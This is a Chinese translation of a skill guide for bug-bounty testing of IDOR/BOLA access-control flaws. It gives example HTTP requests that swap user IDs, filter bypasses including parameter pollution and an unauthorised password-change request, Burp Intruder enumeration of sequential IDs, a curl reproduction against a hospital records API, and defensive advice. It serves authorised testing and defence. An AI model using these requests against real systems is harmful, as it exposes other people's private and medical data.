---
name: insecure-direct-object-reference-idor
title: 不安全直接对象引用（IDOR）/ BOLA
description: 识别并利用不安全直接对象引用（IDOR）或失效的对象级授权（BOLA）漏洞。操纵 HTTP 请求参数或 API Payload 中的内部标识符（例如用户 ID、数据库主键、交易 ID），以未经授权的方式访问、修改或删除属于其他用户的数据。
platforms: [all]
severity_hint: 按实际影响评估（原难度：intermediate）
tags: [idor, bola, broken-access-control, api-security, horizontal-privilege-escalation, burp-suite, bug-bounty]
source: https://github.com/akashrpatil/awesome-offensive-security-skills/blob/main/skills/bug-hunting/business-logic/insecure-direct-object-reference-idor/SKILL.md
license: Apache-2.0
author: CyberSkills-Elite
---

# 不安全直接对象引用（IDOR）/ BOLA

## 使用场景
- 在针对被大量使用的多租户应用（例如 SaaS 平台、银行门户、医疗记录系统）进行严格的 Web 应用或 API 渗透测试时。
- 在发现数字型、顺序型或可预测的对象标识符（例如 `user_id=1254`、`receipt_id=9881`）被显式传递在 URL 路径、查询字符串或 JSON POST 体中时。
- 用于演示严重的水平权限提升，证明用户 A 能够严重操纵用户 B 的敏感财务或私人医疗数据。


## 前置条件
- 漏洞赏金项目授权的范围与目标 URL
- 已配置浏览器代理的 Burp Suite Professional（或 Community）
- 熟悉 OWASP Top 10 与常见 Web 漏洞类别
- 用于模糊测试与枚举的 SecLists 字典

## 工作流程

### 阶段 1：识别目标攻击面（标识符）

```http
# 概念：IDOR 从根本上发生在应用将用户提供的输入用于
# 直接检索数据库对象，却灾难性地未能验证请求
# 用户是否实际拥有或获得授权访问该特定对象时。

# 1. 使用 Burp Suite 捕获典型流量，明确追踪标识符存在的位置。

# 示例 A：URL 参数
GET /api/v1/user/profile?user_id=45091 HTTP/1.1
Authorization: Bearer <USER_A_TOKEN>

# 示例 B：JSON POST 体（隐藏逻辑）
POST /api/v1/payments/refund HTTP/1.1
Authorization: Bearer <USER_A_TOKEN>
{
    "transaction_id": 88412,
    "amount": 50.00
}

# 示例 C：RESTful URI 路径
DELETE /api/v1/documents/invoice_339.pdf HTTP/1.1
Authorization: Bearer <USER_A_TOKEN>
```

### 阶段 2：漏洞验证（攻击）

```http
# 概念：尝试水平权限提升。我们操纵属于自己账户的标识符，
# 去指向一个我们并不拥有的标识符，并使用我们标准的
# 低权限 token。

# 1. 在平台上创建两个不同的账户：
# 账户 A（攻击者）：user_id = 45091
# 账户 B（受害者）：user_id = 45092（确保你控制账户 B，以便合法地验证影响！）

# 2. 使用账户 A 的会话 Token 重放该 HTTP 请求，但请求账户 B 的 ID。
GET /api/v1/user/profile?user_id=45092 HTTP/1.1
Authorization: Bearer <USER_A_TOKEN>

# 3. 分析服务器的 HTTP 响应：
# 结果 A（安全）：HTTP 403 Forbidden 或 401 Unauthorized。（服务器检查了授权）。
# 结果 B（安全）：HTTP 404 Not Found。（服务器有效地混淆了目标）。
# 结果 C（存在漏洞 - IDOR）：HTTP 200 OK
{
    "username": "victimUser22",
    "email": "victim_b@corporate.com",
    "ssn": "xxx-xx-1234",
    "credit_card": "4111-xxxx-xxxx-4444"
}
```

### 阶段 3：高级 IDOR 机理（绕过）

```http
# 概念：开发者有时会尝试以不安全的方式修补 IDOR。请绕过幼稚的过滤器。

# 1. 参数污染（HPP）：
# 提供两次该参数。WAF 明确检查第一个参数（`user_id=45091`），
# 但后端数据库隐式执行的是查询第二个参数（`user_id=45092`）。
GET /api/v1/profile?user_id=45091&user_id=45092

# 2. 数组/JSON 注入：
# 将期望的整数在 JSON 中转换为多值数组。
{"user_id": [45091, 45092]}

# 3. 方法替换（RESTful 失败案例）：
# 一名开发者完美地保护了 `GET /api/users/22`（读取访问受限），却粗心大意
# 地忽略了保护修改端点。
POST /api/users/22/change_password 
{"new_password": "Hacked123!"}

# 4. 不安全的 GUID/UUID 可预测性：
# 如果标识符是像 `123e4567-e89b-12d3...` 这样的通用唯一 ID（UUID），
# 暴力猜测 IDOR 是不可能的。然而，如果该 UUID 在公共论坛、其他 API 响应
# 或 JavaScript 变量中被意外泄露，则捕获它并直接
# 重放到存在漏洞的端点参数中。
```

### 阶段 4：自动化（Autorize / Burp Intruder）

```text
# 概念：手动测试成千上万个不同的 ID 十分乏味。将其横向自动化。

# 1. Burp Suite Intruder（暴力破解顺序 ID）：
# 将 `GET /api/documents/invoice_§331§` 发送到 Intruder。
# Payload：数字顺序（300 到 400）。
# 分析输出，明确搜索 `HTTP 200 OK`，查找暴露其他组织发票的响应。

# 2. Autorize（Burp 扩展）：
# 向 Autorize 提供高权限 Admin 用户的原始认证 token。
# 使用完全未认证的浏览器浏览应用。
# Autorize 自动重放每个未认证请求并插入 Admin token，可视化地
# 精确绘制出哪些端点不安全地泄露数据或绕过全局角色检查执行操作。
```

#### 决策点 🔀
```mermaid
flowchart TD
    A[捕获应用 HTTP 流量] --> B[识别对象引用参数（ID、文件名）]
    B --> C[创建测试账户 A 并验证账户 B]
    C --> D[将指向对象 A 的参数 ID 修改为对象 B]
    D --> E[使用账户 A 的 token 重放修改后的请求]
    E --> F{HTTP 响应结果？}
    F -->|401/403/404| G[端点安全。不存在 IDOR 漏洞。]
    F -->|200 OK（返回用户 B 的数据）| H[发现 IDOR！水平权限提升已确认。]
    H --> I[提升严重程度：查明 DELETE 或 POST 方法是否也盲目接受该存在漏洞的 ID]
```


## 🔵 蓝队检测与防御
- **实施健壮的访问控制矩阵**：如果授权在后端架构上以数学方式被内在强制执行，IDOR 就不可能存在。每一个从数据库获取对象的请求都必须执行条件查询：`SELECT * FROM invoices WHERE invoice_id = [Requested_ID] AND owner_user_id = [Current_Session_User_ID]`。如果会话 ID 与数据库所有者 ID 不匹配，则安全地返回空结果。
- **使用密码学安全的 UUID**：在所有 API 开发中弃用可预测的自增整数（例如 `user_id=1, 2, 3`）。完全迁移到 UUIDv4 字符串（例如 `f47ac10b-58cc-4372-a567-0e02b2c3d479`）。虽然 UUID 并不能直接"修复"授权缺失，但它们从根本上使攻击者无法通过数学手段猜出盲目的横向遍历结果，从而大幅减少大规模的自动化数据暴露。
- **间接对象引用**：不要在公共 HTTP 参数中使用真实的数据库主键，而应部署仅存储在用户活动会话状态中的密码学映射字典（间接引用）。将 `File A` 映射到 `Value 1`，`File C` 映射到 `Value 2`。请求 `Value 3` 的攻击者同样会失败，因为该映射唯一地绑定在已认证的会话上下文中。

## 关键概念
| 概念 | 描述 |
|---------|-------------|
| IDOR（不安全直接对象引用） | 一种被归类于 OWASP 失效访问控制的普遍漏洞。当应用使用开发者创建的标识符提供对对象的直接访问，却未执行健壮的参数级授权检查时，就会发生该漏洞 |
| BOLA（失效的对象级授权） | 同一漏洞在 OWASP API Security Top 10（API1:2023）中的原生术语映射，强调其在 REST/GraphQL 无状态架构中的严重流行程度 |
| 水平权限提升 | 将访问权限扩展到属于另一个具有完全相同权限或角色级别的用户的资源、文件或能力（例如用户 A 入侵用户 B） |
| UUID（通用唯一标识符） | 一种 128 位算法字符串，几乎可以保证全局唯一性。使用 UUIDv4 从根本上消除了纯粹的顺序参数猜测攻击 |

## 输出格式
```
漏洞赏金提交：医疗患者记录 API 中的严重 IDOR
======================================================================
漏洞：失效的对象级授权（BOLA）
严重程度：严重（CVSS 9.1）— 大规模 PII 暴露
端点：`GET https://patient-portal.hospital.com/api/v2/records/{patient_id}/diagnostics`

描述：
在该门户的主诊断检索 API 架构中发现了一个严重的失效对象级授权漏洞。

当一名标准的低权限患者成功通过认证后，系统会分配一个 JWT 会话 token 来认证请求。然而，应用不安全地在 RESTful URL 路径中接受 `{patient_id}`，从根本上使用这个未经校验的整数直接查询后端数据库。

攻击者只需捕获自己的合法请求，例如：`GET /api/v2/records/55104/diagnostics`，并将数字标识符恶意修改为 `55105`，便成功绕过了所有访问控制方法。

服务器明确返回一个 `200 OK` JSON 文档，详细列出高度机密的临床检验结果、X 光链接以及完全属于另一位未经授权的患者的医生笔记。

复现步骤：
```bash
curl -i -s -k -X 'GET' \
    -H 'Authorization: Bearer my_attacker_jwt_token' \
    'https://patient-portal.hospital.com/api/v2/records/55105/diagnostics'
```

影响：
由于 {patient_id} 整数是顺序的（自增数据库键），利用 Burp Suite Intruder 的攻击者可以在不到一小时内从 ID `1` 顺序遍历到 `99999`，下载整个医院登记册的完整私人医疗信息（PHI），造成毁灭性的合规灾难。
```


## 📚 共享资源
> 关于适用于所有漏洞类别的跨领域方法论，请参阅：
> - [`_shared/references/elite-chaining-strategy.md`](../_shared/references/elite-chaining-strategy.md) — 漏洞利用链方法论与高赏金链式组合模式
> - [`_shared/references/elite-report-writing.md`](../_shared/references/elite-report-writing.md) — 面向 HackerOne 优化的报告写作、CWE 快速参考
> - [`_shared/references/real-world-bounties.md`](../_shared/references/real-world-bounties.md) — 按漏洞类别整理的已披露真实赏金案例

## 参考资料
- OWASP API Security Top 10：[API1:2023 - Broken Object Level Authorization](https://owasp.org/API-Security/editions/2023/en/0xa1-broken-object-level-authorization/)
- PortSwigger：[Insecure direct object references (IDOR)](https://portswigger.net/web-security/access-control/idor)
- HackerOne：[IDOR Bug Bounty Reports](https://hackerone.com/hacktivity?querystring=idor)

---

> 来源：[awesome-offensive-security-skills](https://github.com/akashrpatil/awesome-offensive-security-skills/blob/main/skills/bug-hunting/business-logic/insecure-direct-object-reference-idor/SKILL.md)
> 作者：CyberSkills-Elite；许可证：Apache-2.0
> 本文件为中文逐句翻译；代码块、命令、Payload、URL 与专有名词保持原文，结构未做删改。
